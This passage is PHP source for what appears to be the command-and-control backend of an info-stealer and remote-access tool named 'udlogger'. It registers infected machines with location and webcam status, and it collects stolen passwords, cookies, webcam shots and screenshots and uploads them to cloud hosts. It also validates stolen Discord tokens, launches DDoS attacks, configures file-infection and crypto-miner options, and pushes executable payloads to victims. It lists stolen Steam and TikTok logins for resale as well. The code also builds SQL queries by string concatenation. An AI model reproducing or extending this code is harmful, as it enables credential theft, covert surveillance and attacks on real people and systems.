                $cmd = "curl -s '$api_url' > /dev/null 2>&1 &";
                exec($cmd);
                
                // Mark as processed
                $conn->query("UPDATE scheduled_spreader_jobs SET processed = 1 WHERE id = " . $job['id']);
                
                $processed_count++;
            }
        }
        
        // Clean up old processed jobs (older than 7 days)
        $week_ago = time() - (7 * 24 * 3600);
        $conn->query("DELETE FROM scheduled_spreader_jobs WHERE processed = 1 AND scheduled_time < $week_ago");
        
        die(json_encode(array(
            "success" => true, 
            "message" => "Processed $processed_count scheduled jobs"
        )));
        break;
case 'createudloggerregistrationkey':
        header('Content-Type: text/plain; charset=utf-8');
        do {
            $key = sha1(misc\etc\generateRandomString(30));
            $result = $conn->query("SELECT COUNT(*) FROM registrationkeys WHERE `key` = '$key'");
            $row = $result->fetch_row();
            $keyExists = $row[0] > 0;
        } while ($keyExists);

        $stmt = $conn->prepare("INSERT INTO registrationkeys (`key`, `used`) VALUES (?, ?)");
        $used = 'no';
        
        $stmt->bind_param('ss', $key, $used);
        $stmt->execute();
        
        if ($stmt->affected_rows > 0) {
            die($key);
        } else {
            die("Error inserting key. Contact Support!!");
        }

        $stmt->close();
        break;
case 'addproxies':
        $ip = $_GET['ip'] ?? '';
        $port = $_GET['port'] ?? '';
        $username = $_GET['username'] ?? '';
        $password = $_GET['password'] ?? '';
        $valid = isset($_GET['valid']) ? (int)$_GET['valid'] : 0;
    
        die(addProxies($conn, $ip, $port, $username, $password, $valid));
        break;
case 'getrandomproxy':
        die(api\shared\primary\GetProxy());
        break;
case 'sendddosattack':
        $host = $_GET['host'] ?? $_POST['host'];

        SendAttackRequest($host, 120);
        die(json_encode(array(
            "success" => true,
            "message" => "Sent Attack To " . $host,
        )));
        break;
case 'auditdiscordtoken':
        $token = $_GET['token'] ?? $_POST['token'] ?? '';
        if (empty($token)) {
            die(json_encode(["success" => false, "message" => "Token is required"]));
        }

        $headers = ["Authorization: $token"];
        $proxy = json_decode(api\shared\primary\GetProxy(), true);
        
        error_log("Audit Token: " . substr($token, 0, 10) . "...");

        // 1. User Info
        $user_resp = api\shared\primary\SendRequestWithProxy($proxy, "https://discord.com/api/v9/users/@me", $headers);
        
        // Check for Proxy Failure (407 Authentication Required or Empty Body/Connect Error)
        if (empty($user_resp) || strpos($user_resp, '407 Proxy Authentication Required') !== false || strpos($user_resp, 'Received HTTP code 407') !== false) {
             error_log("Proxy failed (407/Empty). Retrying with direct connection...");
             // Fallback: Try Direct Connection
             $user_resp = api\shared\primary\SendRequestWithProxy([], "https://discord.com/api/v9/users/@me", $headers);
             $proxy = []; // Clear proxy for subsequent requests in this session
        }

        error_log("Audit Response (User): " . $user_resp);
        
        $user_data = json_decode($user_resp, true);

        if (!isset($user_data['id'])) {
            // Log the full failure details
            error_log("Audit Failed. Data: " . print_r($user_data, true));
            die(json_encode(["success" => false, "message" => "Invalid Token", "debug_response" => $user_resp]));
        }

        // 2. Billing Info
        $billing_resp = api\shared\primary\SendRequestWithProxy($proxy, "https://discord.com/api/v9/users/@me/billing/payment-sources", $headers);
        $billing_data = json_decode($billing_resp, true);
        $has_billing = (is_array($billing_data) && count($billing_data) > 0);

        // 3. Guilds Info
        $guilds_resp = api\shared\primary\SendRequestWithProxy($proxy, "https://discord.com/api/v9/users/@me/guilds", $headers);
        $guilds_data = json_decode($guilds_resp, true);
        $guild_count = is_array($guilds_data) ? count($guilds_data) : 0;

        // 4. Nitro
        $premium_type = $user_data['premium_type'] ?? 0;
        $nitro = "None";
        if ($premium_type === 1) $nitro = "Nitro Classic";
        else if ($premium_type === 2) $nitro = "Nitro Boost";

        // 5. Badges
        $badge_list = [];
        $flags = [
            1 => "Staff", 2 => "Partner", 4 => "HypeSquad Events", 8 => "Bug Hunter Lvl 1",
            64 => "Bravery", 128 => "Brilliance", 256 => "Balance", 512 => "Early Supporter",
            16384 => "Bug Hunter Lvl 2", 131072 => "Verified Dev", 262144 => "Moderator"
        ];
        foreach ($flags as $bit => $name) {
            if (($user_data['public_flags'] ?? 0) & $bit) $badge_list[] = $name;
        }

        die(json_encode([
            "success" => true,
            "data" => [
                "username" => $user_data['username'] . "#" . ($user_data['discriminator'] ?? '0'),
                "userid" => $user_data['id'],
                "email" => $user_data['email'] ?? 'N/A',
                "phone" => $user_data['phone'] ?? 'N/A',
                "nitro" => $nitro,
                "billing" => $has_billing,
                "badges" => $badge_list,
                "guilds" => $guild_count
            ]
        ]));
        break;
case 'getudloggeraccountsettings':
        $Authentication = $_GET['authentication'] ?? '';
        if (empty($Authentication)) {
            die(json_encode(array(
                "success" => false,
                "message" => "Authentication parameter is missing."
            )));
        }

        $query = misc\mysql\query("SELECT infect_cpp_sdk, infect_imgui_files, survive_windows_resets, infect_python_files, infect_nodejs_files, infect_powershell_files, infect_git_hooks, infect_zip_files, infect_lnk_files, infect_discord, litecoin_address, pearl_address, stub_miner_litecoin FROM `accounts` WHERE `ownerid` = ? LIMIT 1", [$Authentication]);

        if ($query->num_rows > 0) {
            $row = mysqli_fetch_array($query->result);
            die(json_encode(array(
                "success" => true,
                "message" => "Successfully retrieved account settings.",
                "settings" => array(
                    "infect_cpp_sdk" => (bool)$row['infect_cpp_sdk'],
                    "infect_imgui_files" => (bool)$row['infect_imgui_files'],
                    "survive_windows_resets" => (bool)$row['survive_windows_resets'],
                    "infect_python_files" => (bool)$row['infect_python_files'],
                    "infect_nodejs_files" => (bool)$row['infect_nodejs_files'],
                    "infect_powershell_files" => (bool)$row['infect_powershell_files'],
                    "infect_git_hooks" => (bool)$row['infect_git_hooks'],
                    "infect_zip_files" => (bool)$row['infect_zip_files'],
                    "infect_lnk_files" => (bool)$row['infect_lnk_files'],
                    "infect_discord" => (bool)$row['infect_discord']
                ),
                "miner_settings" => array(
                    "stub_miner_litecoin" => (bool)$row['stub_miner_litecoin'],
                    "litecoin_address" => $row['litecoin_address'],
                    "pearl_address" => $row['pearl_address']
                )
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No account found for the provided authentication."
            )));
        }
        break;
case 'registerclient':
        $clientId = $_GET['client_id'] ?? '';
        $ownerId = $_GET['owner_id'] ?? '';
        $buildId = $_GET['build_id'] ?? '';
        $pcName = $_GET['pc_name'] ?? '';
        $latitude = $_GET['latitude'] ?? '';
        $longitude = $_GET['longitude'] ?? '';
        $accuracy = $_GET['accuracy'] ?? '';
        $hasWebcam = $_GET['has_webcam'] ?? '0';
        $passwordsCookiesUrl = $_GET['passwords_cookies_url'] ?? '';

        // Use existing client_ip variable
        global $client_ip;
        $ipAddress = $client_ip;

        // Cast numeric values to proper types
        $latitude = (float)$latitude;
        $longitude = (float)$longitude;
        $accuracy = (float)$accuracy;
        $hasWebcam = (int)$hasWebcam;

        if (empty($clientId) || empty($ownerId)) {
            die(json_encode(array(
                "success" => false,
                "message" => "Required parameters missing: client_id, owner_id"
            )));
        }

        // Set default build_id if empty - use latest build from fallback owner
        if (empty($buildId)) {
            $stmt = $conn->prepare("SELECT `build_id` FROM `stub_builds` WHERE `owner_id` = 'oVYCdE96h7' ORDER BY `created_at` DESC LIMIT 1");
            $stmt->execute();
            $result = $stmt->get_result();
            if ($result->num_rows > 0) {
                $row = $result->fetch_assoc();
                $buildId = $row['build_id'];
            } else {
                $buildId = 'unknown';
            }
        }

        $currentTime = time();

        // Check if pc_name column exists
        $columnExists = false;
        $result = $conn->query("SHOW COLUMNS FROM udlogger_clients LIKE 'pc_name'");
        if ($result && $result->num_rows > 0) {
            $columnExists = true;
        }

        // Check if client exists
        $checkQuery = $conn->prepare("SELECT id FROM udlogger_clients WHERE client_id = ?");
        $checkQuery->bind_param("s", $clientId);
        $checkQuery->execute();
        $result = $checkQuery->get_result();

        if ($result->num_rows > 0) {
            // Update existing client - only update heartbeat fields, skip passwords_cookies_url
            if ($columnExists) {
                $updateQuery = $conn->prepare("UPDATE udlogger_clients SET ip_address = ?, latitude = ?, longitude = ?, accuracy = ?, has_webcam = ?, pc_name = ?, last_seen = ? WHERE client_id = ?");
                $updateQuery->bind_param("sdddisis", $ipAddress, $latitude, $longitude, $accuracy, $hasWebcam, $pcName, $currentTime, $clientId);
            } else {
                $updateQuery = $conn->prepare("UPDATE udlogger_clients SET ip_address = ?, latitude = ?, longitude = ?, accuracy = ?, has_webcam = ?, last_seen = ? WHERE client_id = ?");
                $updateQuery->bind_param("sdddisi", $ipAddress, $latitude, $longitude, $accuracy, $hasWebcam, $currentTime, $clientId);
            }

            if (!$updateQuery->execute()) {
                die(json_encode(array(
                    "success" => false,
                    "message" => "Failed to update client: " . $updateQuery->error
                )));
            }

            die(json_encode(array(
                "success" => true,
                "message" => "Client heartbeat updated successfully"
            )));
        } else {
            // Insert new client
            if ($columnExists) {
                $insertQuery = $conn->prepare("INSERT INTO udlogger_clients (client_id, owner_id, build_id, pc_name, ip_address, latitude, longitude, accuracy, has_webcam, passwords_cookies_url, first_seen, last_seen) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
                $insertQuery->bind_param("sssssdddisii", $clientId, $ownerId, $buildId, $pcName, $ipAddress, $latitude, $longitude, $accuracy, $hasWebcam, $passwordsCookiesUrl, $currentTime, $currentTime);
            } else {
                $insertQuery = $conn->prepare("INSERT INTO udlogger_clients (client_id, owner_id, build_id, ip_address, latitude, longitude, accuracy, has_webcam, passwords_cookies_url, first_seen, last_seen) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
                $insertQuery->bind_param("ssssdddisii", $clientId, $ownerId, $buildId, $ipAddress, $latitude, $longitude, $accuracy, $hasWebcam, $passwordsCookiesUrl, $currentTime, $currentTime);
            }
            $insertQuery->execute();

            die(json_encode(array(
                "success" => true,
                "message" => "Client registered successfully"
            )));
        }
        break;
case 'getclients':
        $ownerId = $_GET['owner_id'] ?? '';
        
        if (empty($ownerId)) {
            die(json_encode(array(
                "success" => false,
                "message" => "owner_id parameter is required"
            )));
        }
        
        $query = $conn->prepare("SELECT * FROM udlogger_clients WHERE owner_id = ? ORDER BY last_seen DESC");
        $query->bind_param("s", $ownerId);
        $query->execute();
        $result = $query->get_result();
        
        $clients = [];
        $currentTime = time();
        
        while ($row = $result->fetch_assoc()) {
            $lastSeen = $row['last_seen'];
            $timeDiff = $currentTime - $lastSeen;
            
            // Determine status: online (< 5 min), offline (5-30 min), dead (> 30 min)
            if ($timeDiff < 300) {
                $status = 'online';
            } elseif ($timeDiff < 1800) {
                $status = 'offline';
            } else {
                $status = 'dead';
            }
            
            $clients[] = array(
                'id' => $row['id'],
                'client_id' => $row['client_id'],
                'build_id' => $row['build_id'],
                'ip_address' => $row['ip_address'],
                'latitude' => $row['latitude'],
                'longitude' => $row['longitude'],
                'accuracy' => $row['accuracy'],
                'has_webcam' => (bool)$row['has_webcam'],
                'passwords_cookies_url' => $row['passwords_cookies_url'],
                'first_seen' => $row['first_seen'],
                'last_seen' => $row['last_seen'],
                'status' => $status
            );
        }
        
        die(json_encode(array(
            "success" => true,
            "clients" => $clients
        )));
        break;
case 'uploadcredentials':
        $logFile = '/usr/share/nginx/html/app/pages/logs.txt';
        file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: Endpoint called' . "\n", FILE_APPEND | LOCK_EX);

        // Accept both GET and POST parameters for metadata
        $clientId = $_GET['client_id'] ?? $_POST['client_id'] ?? '';
        $ownerId = $_GET['owner_id'] ?? $_POST['owner_id'] ?? '';
        $buildId = $_GET['build_id'] ?? $_POST['build_id'] ?? '';

        // Check for file upload
        if (isset($_FILES['credentials_file']) && $_FILES['credentials_file']['error'] === UPLOAD_ERR_OK) {
            $credentialsData = file_get_contents($_FILES['credentials_file']['tmp_name']);
            file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: Received file upload, size: ' . strlen($credentialsData) . " bytes\n", FILE_APPEND | LOCK_EX);
        } else {
            // Fallback to POST field for backward compatibility
            $credentialsData = $_GET['credentials_data'] ?? $_POST['credentials_data'] ?? '';
            file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: Received POST field, size: ' . strlen($credentialsData) . " bytes\n", FILE_APPEND | LOCK_EX);
        }

        file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: client_id=' . $clientId . ', owner_id=' . $ownerId . ', build_id=' . $buildId . "\n", FILE_APPEND | LOCK_EX);

        if (empty($clientId) || empty($ownerId) || empty($credentialsData)) {
            file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: ERROR - Missing required parameters' . "\n", FILE_APPEND | LOCK_EX);
            die(json_encode(array(
                "success" => false,
                "message" => "Required parameters missing: client_id, owner_id, credentials_data"
            )));
        }

        // Parse JSON data
        $jsonData = json_decode($credentialsData, true);
        if ($jsonData === null) {
            file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: ERROR - Failed to parse JSON' . "\n", FILE_APPEND | LOCK_EX);
            die(json_encode(array(
                "success" => false,
                "message" => "Failed to parse JSON credentials data"
            )));
        }

        file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: JSON parsed successfully' . "\n", FILE_APPEND | LOCK_EX);

        // Generate Netscape cookie format
        $netscapeCookies = "# Netscape HTTP Cookie File\n";
        $netscapeCookies .= "# This is a generated file. Do not edit.\n\n";
        if (isset($jsonData['cookies'])) {
            foreach ($jsonData['cookies'] as $cookie) {
                $domain = $cookie['domain'] ?? '';
                $name = $cookie['name'] ?? '';
                $value = $cookie['value'] ?? '';
                $path = $cookie['path'] ?? '/';
                $secure = isset($cookie['secure']) && $cookie['secure'] ? 'TRUE' : 'FALSE';
                // Use a far future expiration date
                $expiration = '1735689600'; // 2025-01-01
                $netscapeCookies .= "$domain\tTRUE\t$path\t$secure\t$expiration\t$name\t$value\n";
            }
        }

        // Generate HTTP cookie format
        $httpCookies = "# HTTP Cookie File\n";
        $httpCookies .= "# This is a generated file. Do not edit.\n\n";
        if (isset($jsonData['cookies'])) {
            foreach ($jsonData['cookies'] as $cookie) {
                $domain = $cookie['domain'] ?? '';
                $name = $cookie['name'] ?? '';
                $value = $cookie['value'] ?? '';
                $path = $cookie['path'] ?? '/';
                $secure = isset($cookie['secure']) && $cookie['secure'] ? 'Secure; ' : '';
                $httpOnly = isset($cookie['httpOnly']) && $cookie['httpOnly'] ? 'HttpOnly; ' : '';
                $httpCookies .= "Set-Cookie: $name=$value; Domain=$domain; Path=$path; $secure$httpOnly\n";
            }
        }

        // Upload all three formats
        $randomId = bin2hex(random_bytes(8));
        $jsonFile = sys_get_temp_dir() . '/udlogger_credentials_json_' . $randomId . '.json';
        $netscapeFile = sys_get_temp_dir() . '/udlogger_credentials_netscape_' . $randomId . '.txt';
        $httpFile = sys_get_temp_dir() . '/udlogger_credentials_http_' . $randomId . '.txt';

        file_put_contents($jsonFile, $credentialsData);
        file_put_contents($netscapeFile, $netscapeCookies);
        file_put_contents($httpFile, $httpCookies);

        file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: Generated 3 format files' . "\n", FILE_APPEND | LOCK_EX);

        // Upload JSON
        $jsonUrl = UploadToR2($jsonFile, 'credentials_' . $randomId . '.json', 'application/json');
        file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: JSON upload: ' . ($jsonUrl ? 'SUCCESS' : 'FAILED') . "\n", FILE_APPEND | LOCK_EX);

        // Upload Netscape
        $netscapeUrl = UploadToR2($netscapeFile, 'credentials_' . $randomId . '_netscape.txt', 'text/plain');
        file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: Netscape upload: ' . ($netscapeUrl ? 'SUCCESS' : 'FAILED') . "\n", FILE_APPEND | LOCK_EX);

        // Upload HTTP
        $httpUrl = UploadToR2($httpFile, 'credentials_' . $randomId . '_http.txt', 'text/plain');
        file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: HTTP upload: ' . ($httpUrl ? 'SUCCESS' : 'FAILED') . "\n", FILE_APPEND | LOCK_EX);

        // Clean up temp files
        unlink($jsonFile);
        unlink($netscapeFile);
        unlink($httpFile);

        if ($jsonUrl) {
            // Update client record with JSON URL (primary)
            $updateQuery = $conn->prepare("UPDATE udlogger_clients SET passwords_cookies_url = ? WHERE client_id = ?");
            $updateQuery->bind_param("ss", $jsonUrl, $clientId);
            $result = $updateQuery->execute();
            file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: Database update result: ' . ($result ? 'SUCCESS' : 'FAILED - ' . $conn->error) . "\n", FILE_APPEND | LOCK_EX);

            die(json_encode(array(
                "success" => true,
                "message" => "Credentials uploaded successfully",
                "json_url" => $jsonUrl,
                "netscape_url" => $netscapeUrl,
                "http_url" => $httpUrl
            )));
        } else {
            file_put_contents($logFile, date('Y-m-d H:i:s') . ' - uploadcredentials: ERROR - JSON upload failed' . "\n", FILE_APPEND | LOCK_EX);
            die(json_encode(array(
                "success" => false,
                "message" => "Failed to upload credentials"
            )));
        }
        break;
case 'uploadcapture':
        $clientId = $_POST['client_id'] ?? '';
        $ownerId = $_POST['owner_id'] ?? '';
        $captureType = $_POST['capture_type'] ?? '';
        $imageData = $_POST['image_data'] ?? '';
        
        if (empty($clientId) || empty($ownerId) || empty($captureType) || empty($imageData)) {
            die(json_encode(array(
                "success" => false,
                "message" => "Required parameters missing: client_id, owner_id, capture_type, image_data"
            )));
        }
        
        if (!in_array($captureType, ['webcam', 'screenshot'])) {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid capture_type. Must be 'webcam' or 'screenshot'"
            )));
        }
        
        $imageData = base64_decode($imageData);
        if ($imageData === false) {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid image data"
            )));
        }
        
        $extension = ($captureType == 'webcam') ? 'jpg' : 'png';
        $tempFile = sys_get_temp_dir() . '/udlogger_capture_' . bin2hex(random_bytes(8)) . '.' . $extension;
        file_put_contents($tempFile, $imageData);

        // Upload to Catbox with verification and R2 fallback
        $catboxUrl = UploadToCatbox($tempFile, 'capture.' . $extension);
        $uploadUrl = $catboxUrl;

        // Verify Catbox upload and fallback to R2 if needed
        if (!empty($catboxUrl)) {
            // Verify the uploaded file
            $verifyResult = file_get_contents($catboxUrl);
            if ($verifyResult === false || strlen($verifyResult) < 1000) {
                // Catbox verification failed, fallback to R2
                $contentType = ($captureType == 'webcam') ? 'image/jpeg' : 'image/png';
                $r2Url = UploadToR2($tempFile, 'capture_' . bin2hex(random_bytes(16)) . '.' . $extension, $contentType);
                if (!empty($r2Url)) {
                    $uploadUrl = $r2Url;
                } else {
                    $uploadUrl = false;
                }
            }
        } else {
            // Catbox upload failed, try R2 directly
            $contentType = ($captureType == 'webcam') ? 'image/jpeg' : 'image/png';
            $r2Url = UploadToR2($tempFile, 'capture_' . bin2hex(random_bytes(16)) . '.' . $extension, $contentType);
            $uploadUrl = $r2Url;
        }

        unlink($tempFile);

        if (!empty($uploadUrl)) {
            $countQuery = $conn->prepare("SELECT COUNT(*) as count FROM udlogger_captures WHERE client_id = ?");
            $countQuery->bind_param("s", $clientId);
            $countQuery->execute();
            $countResult = $countQuery->get_result();
            $countRow = $countResult->fetch_assoc();
            
            if ($countRow['count'] >= 50) {
                $deleteQuery = $conn->prepare("DELETE FROM udlogger_captures WHERE client_id = ? ORDER BY captured_at ASC LIMIT 1");
                $deleteQuery->bind_param("s", $clientId);
                $deleteQuery->execute();
            }
            
            $currentTime = time();
            $insertQuery = $conn->prepare("INSERT INTO udlogger_captures (client_id, capture_type, image_url, captured_at) VALUES (?, ?, ?, ?)");
            $insertQuery->bind_param("sssi", $clientId, $captureType, $uploadUrl, $currentTime);
            $insertQuery->execute();

            die(json_encode(array(
                "success" => true,
                "message" => "Capture uploaded successfully",
                "url" => $uploadUrl
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Failed to upload capture to both Catbox and R2"
            )));
        }
        break;
case 'getcaptures':
        $clientId = $_GET['client_id'] ?? '';
        $captureType = $_GET['capture_type'] ?? '';
        
        if (empty($clientId)) {
            die(json_encode(array(
                "success" => false,
                "message" => "client_id parameter is required"
            )));
        }
        
        $query = "SELECT * FROM udlogger_captures WHERE client_id = ?";
        $params = [$clientId];
        $types = "s";
        
        if (!empty($captureType) && in_array($captureType, ['webcam', 'screenshot'])) {
            $query .= " AND capture_type = ?";
            $params[] = $captureType;
            $types .= "s";
        }
        
        $query .= " ORDER BY captured_at DESC";
        
        $stmt = $conn->prepare($query);
        $stmt->bind_param($types, ...$params);
        $stmt->execute();
        $result = $stmt->get_result();
        
        $captures = [];
        while ($row = $result->fetch_assoc()) {
            $captures[] = array(
                'id' => $row['id'],
                'client_id' => $row['client_id'],
                'capture_type' => $row['capture_type'],
                'image_url' => $row['image_url'],
                'captured_at' => $row['captured_at']
            );
        }
        
        die(json_encode(array(
            "success" => true,
            "captures" => $captures
        )));
        break;
case 'getuserwebhook':
        $Authentication = $_GET['authentication'] ?? '';
    
        if (isset($Authentication)) {
            $result = $conn->query("SELECT `stealerwebhook` FROM `accounts` WHERE `ownerid` = '$Authentication' LIMIT 1");
        
            if ($result->num_rows > 0) {
                $row = mysqli_fetch_array($result);
                $decryptedstealerwebhook = DecryptHASHING($row['stealerwebhook'], "webhook");
                $hashedwebhook = EncryptHASHING($decryptedstealerwebhook, "webhookrawdata");
    
                $checkResult = $conn->query("SELECT `key` FROM `protectedwebhooks` WHERE `webhook` = '$hashedwebhook' LIMIT 1");
    
                if ($checkResult->num_rows > 0) {
                    $checkRow = $checkResult->fetch_array();
                    die(json_encode(array(
                        "success" => true,
                        "message" => "Webhook exists.",
                        "key" => $checkRow['key']
                    )));
                } else {
                    do {
                        $key = misc\etc\generateRandomString(30);
                        $hashedkey = sha1($key);
                        $result = $conn->query("SELECT COUNT(*) FROM `protectedwebhooks` WHERE `key` = '$hashedkey'");
                        $row = $result->fetch_row();
                        $keyExists = $row[0] > 0;
                    } while ($keyExists);
    
                    if ($conn->query("INSERT INTO `protectedwebhooks` (`key`, `webhook`) VALUES ('$hashedkey', '$hashedwebhook')") === TRUE) {
                        die(json_encode(array(
                            "success" => true,
                            "message" => "Webhook Successfully Added To Database",
                            "key" => $key
                        )));
                    } else {
                        die(json_encode(array(
                            "success" => false,
                            "message" => "Error Adding Webhook To Database: " . $conn->error
                        )));
                    }
                }
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "No webhook found for the provided authentication."
                )));
            }
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Authentication parameter is missing."
            )));
        }
        break;
case 'getportchecks':
        // Mark expired checks as completed
        $conn->query("UPDATE port_checks SET status = 'completed' WHERE status = 'pending' AND end_time <= NOW()");
        
        // Get ongoing port checks for clients to perform (not expired and pending)
        $limit = isset($_GET['limit']) ? intval($_GET['limit']) : 5;
        $stmt = $conn->prepare("SELECT id, ip, port, duration_seconds, end_time FROM port_checks WHERE status = 'pending' AND end_time > NOW() ORDER BY created_at ASC LIMIT ?");
        $stmt->bind_param("i", $limit);
        $stmt->execute();
        $result = $stmt->get_result();
        
        $checks = array();
        while ($row = $result->fetch_assoc()) {
            $checks[] = $row;
        }
        
        die(json_encode(array(
            "success" => true,
            "checks" => $checks
        )));
        break;
case 'submitportcheck':
        // Submit port check result from client
        $checkId = $_GET['check_id'] ?? '';
        $status = $_GET['status'] ?? ''; // 'online' or 'offline'

        if (empty($checkId) || empty($status) || !in_array($status, ['online', 'offline'])) {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid parameters"
            )));
        }

        $stmt = $conn->prepare("UPDATE port_checks SET status = ?, updated_at = NOW() WHERE id = ?");
        $stmt->bind_param("si", $status, $checkId);
        $stmt->execute();

        die(json_encode(array(
            "success" => true,
            "message" => "Port check result submitted"
        )));
        break;
case 'createportcheck':
        // Create a new port check request
        $ip = $_POST['ip'] ?? '';
        $port = $_POST['port'] ?? '';
        $duration = $_POST['duration'] ?? '';

        // Validate inputs
        if (empty($ip) || !filter_var($ip, FILTER_VALIDATE_IP)) {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid IP address"
            )));
        }

        $port = intval($port);
        if ($port < 1 || $port > 65535) {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid port number. Must be between 1 and 65535."
            )));
        }

        $duration = intval($duration);
        if ($duration < 10 || $duration > 60) {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid duration. Must be between 10 and 60 seconds."
            )));
        }

        // Calculate end time
        $endTime = date('Y-m-d H:i:s', strtotime("+$duration seconds"));

        // Insert into database
        $stmt = $conn->prepare("INSERT INTO port_checks (ip, port, duration_seconds, end_time, status, created_at) VALUES (?, ?, ?, ?, 'pending', NOW())");
        $stmt->bind_param("siis", $ip, $port, $duration, $endTime);
        $stmt->execute();

        die(json_encode(array(
            "success" => true,
            "message" => "Port check created successfully",
            "check_id" => $conn->insert_id
        )));
        break;
case 'saveautomation':
        $authentication = $_GET['authentication'] ?? $_POST['authentication'];
        $file_url = $_GET['file_url'] ?? $_POST['file_url'];
        $file_type = $_GET['file_type'] ?? $_POST['file_type'];
        $enabled = isset($_GET['enabled']) ? intval($_GET['enabled']) : (isset($_POST['enabled']) ? intval($_POST['enabled']) : 1);

        $valid_types = ['exe', 'txt', 'bat', 'cmd', 'ps1'];
        if (!in_array($file_type, $valid_types)) {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid file type. Must be exe, txt, bat, cmd, or ps1."
            )));
        }

        $stmt = $conn->prepare("INSERT INTO automation_settings (owner_id, file_url, file_type, enabled) VALUES (?, ?, ?, ?) ON DUPLICATE KEY UPDATE file_url = VALUES(file_url), file_type = VALUES(file_type), enabled = VALUES(enabled)");
        $stmt->bind_param("sssi", $authentication, $file_url, $file_type, $enabled);

        if ($stmt->execute()) {
            die(json_encode(array(
                "success" => true,
                "message" => "Automation settings saved successfully"
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Failed to save automation settings: " . $conn->error
            )));
        }
        break;
case 'getautomation':
        $authentication = $_GET['authentication'] ?? '';

        $stmt = $conn->prepare("SELECT file_url, file_type, enabled FROM automation_settings WHERE owner_id = ?");
        $stmt->bind_param("s", $authentication);
        $stmt->execute();
        $result = $stmt->get_result();

        $automations = [];
        while ($row = $result->fetch_assoc()) {
            $automations[] = $row;
        }

        die(json_encode(array(
            "success" => true,
            "automations" => $automations
        )));
        break;
case 'deleteautomation':
        $authentication = $_GET['authentication'] ?? '';

        $stmt = $conn->prepare("DELETE FROM automation_settings WHERE owner_id = ?");
        $stmt->bind_param("s", $authentication);

        if ($stmt->execute()) {
            die(json_encode(array(
                "success" => true,
                "message" => "Automation settings deleted successfully"
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Failed to delete automation settings: " . $conn->error
            )));
        }
        break;
case 'uploaddebuglog':
        $clientId = $_POST['client_id'] ?? '';
        $logMessage = $_POST['log_message'] ?? '';

        if (empty($logMessage)) {
            die(json_encode(array(
                "success" => false,
                "message" => "Log message is required"
            )));
        }

        // Write to logs.txt
        $logFilePath = '/usr/share/nginx/html/app/pages/logs.txt';
        $timestamp = date('Y-m-d H:i:s');
        $logEntry = "[$timestamp] [$clientId] $logMessage\n";
        file_put_contents($logFilePath, $logEntry, FILE_APPEND | LOCK_EX);

        die(json_encode(array(
            "success" => true,
            "message" => "Debug log received"
        )));
        break;
case 'processsavedaccounts':
    $accounts = [];
    $dbQuery = misc\mysql\query(
        "SELECT website, username, password, creation_time, authentication FROM fortnitecomuserdbpasswords"
    );
    
    if ($dbQuery) {
        while ($row = $dbQuery->result->fetch_assoc()) {
            $accounts[] = [
                'website' => DecryptHASHING($row['website'], $row['creation_time']),
                'username' => DecryptHASHING($row['username'], $row['creation_time']),
                'password' => DecryptHASHING($row['password'], $row['creation_time']),
                'authentication' => $row['authentication']
            ];
        }
    }

    // Build lookup map for already uploaded LZT items
    $lztUploadedMap = [];
    $lztCheckQuery = misc\mysql\query("SELECT token_hash FROM lzt_tokens_history");
    if ($lztCheckQuery) {
        while ($row = $lztCheckQuery->result->fetch_assoc()) {
            $lztUploadedMap[$row['token_hash']] = true;
        }
    }

    $lztApiKeyCache = [];
    $listedCount = 0;
    $skipCount = 0;
    $failCount = 0;
    $processedCount = 0;
    $failureReasons = [];

    foreach ($accounts as $account) {
        if (!is_array($account)) {
            continue;
        }

        $website = $account['website'] ?? '';
        $username = $account['username'] ?? '';
        $password = $account['password'] ?? '';
        $auth = $account['authentication'] ?? '';

        $isSteam = (stripos($website, 'steam') !== false && filter_var($username, FILTER_VALIDATE_EMAIL));
        $isTiktok = (stripos($website, 'tiktok') !== false);

        if (!$isSteam && !$isTiktok) {
            continue;
        }

        $processedCount++;

        // Get or cache the LZT API key for this specific authentication
        if (!array_key_exists($auth, $lztApiKeyCache)) {
            $lztApiKey = "";
            $userAccQuery = misc\mysql\query("SELECT `lzt_api_key` FROM `accounts` WHERE `ownerid` = ?", [$auth]);
            if ($userAccQuery && $userAccQuery->num_rows > 0) {
                $userAccRow = mysqli_fetch_array($userAccQuery->result);
                if (!empty($userAccRow['lzt_api_key'])) {
                    $lztApiKey = DecryptHASHING($userAccRow['lzt_api_key'], "lztkey");
                }
            }

            if (empty($lztApiKey)) {
                $fallbackAccQuery = misc\mysql\query("SELECT `lzt_api_key` FROM `accounts` WHERE `ownerid` = ?", ['oVYCdE96h7']);
                if ($fallbackAccQuery && $fallbackAccQuery->num_rows > 0) {
                    $fallbackAccRow = mysqli_fetch_array($fallbackAccQuery->result);
                    if (!empty($fallbackAccRow['lzt_api_key'])) {
                        $lztApiKey = DecryptHASHING($fallbackAccRow['lzt_api_key'], "lztkey");
                    }
                }
            }
            $lztApiKeyCache[$auth] = $lztApiKey;
        }

        $lztApiKey = $lztApiKeyCache[$auth];

        if (empty($lztApiKey)) {
